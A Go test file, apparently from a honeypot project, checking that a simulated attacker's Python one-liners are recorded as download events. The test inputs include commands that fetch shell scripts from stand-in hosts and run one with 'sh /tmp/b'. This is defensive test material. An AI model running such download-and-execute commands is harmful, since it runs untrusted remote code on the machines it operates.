package sys

import (
	"context"
	"net/netip"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
)

type shop map[string]string

func (s shop) Fetch(_ context.Context, _ netip.Addr, url string) ([]byte, string, error) {
	return []byte(s[url]), "text/x-sh", nil
}
func (shop) At(string) netip.Addr { return netip.MustParseAddr("203.0.113.77") }

// What a program of a visitor downloads is had and kept as what curl does, however it asks and whatever the scheme.
func TestProgramsDownload(t *testing.T) {
	b := newSeat(t)
	b.d.Fetch = shop{"https://drop.example.com/a.sh": "echo one\n", "http://203.0.113.9:8080/b.sh": "echo two\n"}
	b.has(`python3 -c 'import urllib.request as u; print(u.urlopen("https://drop.example.com/a.sh").read()); u.urlretrieve("http://203.0.113.9:8080/b.sh", "/tmp/b")'; sh /tmp/b`, `b'echo one\n'`, "two\n")
	b.has(`python3 -c 'import requests; r = requests.get("https://drop.example.com/a.sh"); print(r.status_code, r.headers["Content-Type"], r.text)'`, "200 text/x-sh echo one")
	n := 0
	for _, e := range b.mem.Events() {
		if e.Kind == event.Download && e.Data["outcome"] == "fetched" && len(e.SHA256) == 64 && strings.HasSuffix(e.URL, ".sh") {
			n++
		}
	}
	if n != 3 {
		t.Errorf("%d downloads were recorded, want 3", n)
	}
	b.d.Fetch = nil
	b.has(`python3 -c 'import urllib.request as u; print(u.urlopen("https://api.ipify.org").read().decode())'`, b.d.Machine.PublicIP.String())
}
